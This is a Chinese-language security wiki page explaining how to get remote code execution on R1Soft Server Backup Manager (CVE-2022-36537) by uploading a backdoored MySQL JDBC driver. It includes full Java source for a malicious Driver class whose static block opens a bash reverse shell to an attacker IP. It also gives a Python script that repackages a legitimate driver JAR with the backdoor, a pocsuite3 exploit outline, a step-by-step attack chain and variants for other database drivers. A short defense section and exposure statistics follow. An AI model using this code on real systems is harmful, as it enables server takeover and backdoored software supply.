---
title: 恶意MySQL JDBC驱动上传实现RCE的通用利用技术原理与实战构造方法
description: 深度解析CVE-2022-36537漏洞中通过ZK框架权限绕过上传恶意MySQL JDBC驱动实现远程代码执行的完整攻击链，涵盖JDBC
  Driver SPI机制滥用、静态代码块命令执行、JAR包构造与植入、pocsuite3自动化利用及全网资产影响测绘分析。
category: program-analysis
tags:
- CVE-2022-36537
- ZK Framework
- R1Soft
- JDBC Driver
- SPI Mechanism
- Java Deserialization
- RCE
- Malicious JAR
- pocsuite3
- Quake
- Asset Mapping
date: 2023-08-15
updated: '2026-11-18'
---
## 概述

本页面系统沉淀 **CVE-2022-36537**（R1Soft Server Backup Manager 基于 ZK Framework 的权限绕过漏洞）实战利用中 **恶意 MySQL JDBC 驱动上传实现 RCE** 的核心技术原理、构造方法与自动化利用流程。该技术利用 Java SPI（Service Provider Interface）机制，通过上传包含恶意静态代码块的 `mysql-connector-java` JAR 包，在目标应用加载驱动时触发任意命令执行，是 Java Web 中间件/框架配置数据库驱动功能点的通用利用手法。

> 交叉引用：[[cve-2022-36537-r1soft-zk-rce]] 页面已完整复现该漏洞的环境搭建、权限绕过（`dt` 参数）、配置文件读取、恶意 JDBC 驱动上传 RCE、pocsuite3 自动化反弹 Shell 及 Agent 接管后渗透全链路，并给出 Quake 全网资产影响测绘数据。本页面聚焦于 **恶意 JDBC 驱动构造与 RCE 原理** 的通用化技术沉淀。

## 核心原理：JDBC SPI 机制与 Driver 类加载时机

### Java SPI 与 `java.sql.Driver` 接口

JDBC 4.0（Java 6）引入 **服务提供者机制**（SPI），驱动程序无需显式 `Class.forName("com.mysql.jdbc.Driver")` 注册，只需在 JAR 包 `META-INF/services/java.sql.Driver` 文件中声明实现类全限定名，`DriverManager` 初始化时会通过 `ServiceLoader` 自动发现并加载。

> 关键点：`DriverManager` 静态初始化块中调用 `loadInitialDrivers()` → `ServiceLoader.load(Driver.class)` → 实例化每个 `Driver` 实现类。**实例化过程会执行类的静态代码块**（`<clinit>`）。

### 恶意 Driver 类设计

```java
package com.mysql.jdbc;

import java.sql.*;
import java.util.*;

public class Driver implements java.sql.Driver {
    // 静态代码块：类加载/实例化时自动执行
    static {
        String linuxCmd = "bash -i >& /dev/tcp/10.xx.xx.xxx/8888 0>&1";
        String winCmd   = "cmd.exe /c calc"; // 演示用，实战替换为反弹 Shell 命令
        try {
            if (System.getProperty("os.name").toLowerCase().contains("win")) {
                Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", winCmd});
            } else {
                Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c", linuxCmd});
            }
        } catch (Exception ignored) { }
    }

    // 以下均为接口空实现，仅为通过编译/加载校验
    @Override public Connection connect(String url, Properties info) throws SQLException { return null; }
    @Override public boolean acceptsURL(String url) throws SQLException { return false; }
    @Override public DriverPropertyInfo[] getPropertyInfo(String url, Properties info) throws SQLException { return new DriverPropertyInfo[0]; }
    @Override public int getMajorVersion() { return 0; }
    @Override public int getMinorVersion() { return 0; }
    @Override public boolean jdbcCompliant() { return false; }
    @Override public Logger getParentLogger() throws SQLFeatureNotSupportedException { return null; }
}
```

**触发条件**：目标应用调用 `DriverManager.getConnection()` 或任何导致 `DriverManager` 初始化的操作（如连接池启动、数据源配置测试），即会加载 `META-INF/services/java.sql.Driver` 中声明的恶意 `Driver` 类并执行静态块。

> 关联技术：[[shellcode-analysis-techniques]] 页面中的 “双层 Shellcode 结合 WinINet 下载 Beacon” 与 “RTF Equation Native 对象 Shellcode 静态提取” 均涉及类加载时机利用；[[fastjson-deserialization-gadgets-shiro-anteros]] 与 [[yso-commons-collections-cc-chain-research]] 展示了 Java 反序列化链中静态代码块/类初始化的类似利用模式。

## 实战构造流程：从源码到恶意 JAR

### 准备基础合法驱动 JAR

下载官方 `mysql-connector-java-5.1.48.jar`（或目标环境兼容版本）作为模板，保证类结构、清单文件、签名元数据完整，绕过应用层完整性校验。

### 解包、替换、重打包自动化脚本（Python + zipfile）

```python
import os, subprocess, zipfile, tempfile, shutil

def build_jdbc_backdoor(java_src_path: str, output_jar: str, template_jar: str = "mysql-connector-java-5.1.48.jar"):
    """
    编译恶意 Driver.java -> 替换模板 JAR 中对应 class -> 生成最终后门 JAR
    """
    with tempfile.TemporaryDirectory() as tmp:
        # 1. 编译恶意类（目标 JDK 1.5 兼容，覆盖旧版环境）
        subprocess.check_call(
            ["javac", "-source", "1.5", "-target", "1.5", java_src_path],
            cwd=tmp
        )
        # 2. 解包模板 JAR
        with zipfile.ZipFile(template_jar, 'r') as zf:
            zf.extractall(tmp)
        # 3. 覆盖 com/mysql/jdbc/Driver.class
        malicious_class = os.path.join(tmp, "com", "mysql", "jdbc", "Driver.class")
        shutil.move(os.path.join(tmp, "Driver.class"), malicious_class)
        # 4. 重打包
        with zipfile.ZipFile(output_jar, 'w', zipfile.ZIP_DEFLATED) as zf:
            for root, _, files in os.walk(tmp):
                for f in files:
                    abs_path = os.path.join(root, f)
                    rel_path = os.path.relpath(abs_path, tmp)
                    zf.write(abs_path, rel_path)
    print(f"[+] Malicious JDBC driver generated: {output_jar}")
```

> 工具链关联：[[pocsuite3-vulnerability-testing-framework]] 提供 PoC 编写框架，可将上述构造集成到 `pocsuite3` 模块实现 “一键编译+上传+触发+反弹 Shell” 全自动化。

### 关键细节：META-INF/services 保持不变

模板 JAR 中 `META-INF/services/java.sql.Driver` 内容为：
```
com.mysql.jdbc.Driver
com.mysql.fabric.jdbc.FabricMySQLDriver
```
重打包时**必须保留该文件**，否则 `ServiceLoader` 无法发现恶意类。

## 攻击链完整复现（CVE-2022-36537 场景）

| 阶段 | 操作 | 技术要点 |
|------|------|----------|
| **1. 权限绕过** | 访问 `/zkau/web/xxx.dsp?dt=...` 获取 `dt` 值与 `JSESSIONID` | ZK Framework `dt` 参数未授权访问敏感资源 |
| **2. 读取配置** | 携带 `dt`/`JSESSIONID` 请求 `/WEB-INF/applicationContext-security.xml` | 确认数据库配置上传入口、类加载路径 |
| **3. 上传恶意 JAR** | 通过 “MySQL Database Driver” 上传功能提交 `jdbc_backdoor.jar` | 后端调用 `DriverManager` 加载驱动 → 触发静态块 |
| **4. 触发 RCE** | 点击 “Test Connection” 或应用重启/连接池初始化 | 反弹 Shell 到攻击者监听端口 |
| **5. 后渗透** | 接管 Agent、横向移动、凭据导出 | 参考 [[cve-2022-36537-r1soft-zk-rce]] “Agent 接管” 章节 |

### pocsuite3 自动化利用关键片段

```python
from pocsuite3.api import (
    Output, POCBase, register_poc, requests, logger,
    OptString, OptIP, OptPort, VUL_TYPE, POC_CATEGORY
)

class R1Soft_JDBC_RCE(POCBase):
    vulID = "CVE-2022-36537"
    version = "1.0"
    author = ["Researcher"]
    vulType = VUL_TYPE.RCE
    category = POC_CATEGORY.EXPLOITS.WEBAPP
    # ... 省略基础信息 ...

    def _build_malicious_jar(self, lhost, lport):
        # 调用上述 build_jdbc_backdoor() 生成 jdbc_backdoor.jar
        pass

    def _exploit(self):
        # 1. 登录/获取 dt/JSESSIONID
        # 2. 上传恶意 JAR
        # 3. 触发 Test Connection
        # 4. 返回 Output(success=True) 并建立会话
        pass
```

> 完整 PoC 代码见 [[cve-2022-36537-r1soft-zk-rce]] 页面 “利用” 章节及 GitHub `numencyber/Vulnerability_PoC/CVE-2022-36537`。

## 通用化利用条件与变体

| 条件 | 说明 | 典型场景 |
|------|------|----------|
| **应用提供数据库驱动上传/配置功能** | 后台管理、安装向导、数据源管理模块 | R1Soft、Jenkins 插件配置、各类 CMS 安装向导、BI 报表工具 |
| **上传校验不严** | 仅校验文件后缀 `.jar`、未校验签名/类内容 | 多数 Java Web 管理后台 |
| **应用会在上传后或重启时加载驱动** | 调用 `DriverManager.getConnection()`、连接池初始化、测试连接 | 点击 “Test Connection”、保存数据源配置、服务重启 |
| **目标 JDK 版本兼容** | 恶意类编译 `target` 版本 ≤ 目标运行时版本 | `javac -source 1.5 -target 1.5` 覆盖最广 |

### 变体技术：PostgreSQL / Oracle / SQL Server 驱动

相同原理适用于任何实现 `java.sql.Driver` 的 JDBC 驱动：
- `org.postgresql.Driver`
- `oracle.jdbc.OracleDriver`
- `com.microsoft.sqlserver.jdbc.SQLServerDriver`

只需在对应包名下植入恶意 `Driver` 类，并在 `META-INF/services/java.sql.Driver` 注册该类名。

## 防御与检测指引

| 层面 | 措施 |
|------|------|
| **应用层** | 1. 禁用/移除生产环境 “上传数据库驱动” 功能；<br>2. 若必须保留，实施 **JAR 签名验证**、**类字节码静态分析**（检测 `<clinit>` 中 `Runtime.exec`/`ProcessBuilder` 调用）；<br>3. 上传后隔离加载：在受限 ClassLoader/沙箱中实例化驱动并校验行为。 |
| **运行时** | 1. Java Agent / RASP 监控 `DriverManager.loadInitialDrivers()`、`ServiceLoader.load()` 调用栈；<br>2. 禁止 `Runtime.exec`、`ProcessBuilder.start`、JNI 本地方法调用（配合 SecurityManager/RASP）；<br>3. 网络层：出站连接仅允许必要 IP/端口，阻断反弹 Shell。 |
| **资产测绘** | 使用 [[cve-2022-36537-r1soft-zk-rce]] 中 Quake 语法 `app:"R1Soft服务器备份管理器"` 定位资产，结合漏洞扫描器（[[pocsuite3-vulnerability-testing-framework]]、[[sqlmap-comprehensive-guide]] 等）批量验证。 |

## 影响范围与资产测绘数据（摘自 Quake 全网扫描）

| 维度 | 统计结果 |
|------|----------|
| **全网独立 IP** | 4,079 个 |
| **涉及服务条目** | 57,972 条 |
| **Top 1 国家** | 美国（15,865 服务） |
| **Top 2-7 国家** | 加拿大(8,989)、澳大利亚(4,385)、英国(3,550)、德国(3,370)、南非(2,237)、西班牙(2,097) |
| **中国地区分布** | 香港(180)、安徽(49)、北京(4) |

> 详细图表见 [[cve-2022-36537-r1soft-zk-rce]] 页面 “漏洞影响” 章节。

## 交叉引用知识图谱

- [[cve-2022-36537-r1soft-zk-rce]] — 完整漏洞复现、环境搭建、自动化利用、Agent 后渗透、Quake 测绘数据
- [[pocsuite3-vulnerability-testing-framework]] — PoC/EXP 开发框架，支持恶意 JAR 构造集成
- [[shellcode-analysis-techniques]] — 类加载时机利用、静态代码块执行、双层 Shellcode 技术对比
- [[fastjson-deserialization-gadgets-shiro-anteros]] — Java 反序列化链中静态初始化利用模式
- [[yso-commons-collections-cc-chain-research]] — CommonsCollections 利用链优化，展示类初始化触发技巧
- [[jdbc-driver-rce]] — （待创建）JDBC 驱动 RCE 通用技术专题页
- [[zk-framework-security]] — （待创建）ZK Framework 安全攻防专题页

## 参考资料

1. 原文归档：[ZK框架权限绕过漏洞导致R1Soft Server Backup Manager系统RCE](http://mp.weixin.qq.com/s?__biz=Mzk0NzE4MDE2NA==&mid=2247487319&idx=1&sn=14478662bdd685f0869f3269348cc588)
2. 技术分析详解：https://tttang.com/archive/1833/
3. PoC 代码仓库：https://github.com/numencyber/Vulnerability_PoC/tree/main/CVE-2022-36537
4. Quake 资产测绘平台：https://quake.360.cn/

---
*页面维护者：数字知识库策展人 | 最后更新：2023-08-15 | 标签体系版本：v1.2*

## 来源

- [360Quake空间测绘-202011-202304_10](../sources/360Quake空间测绘-202011-202304_10.md)
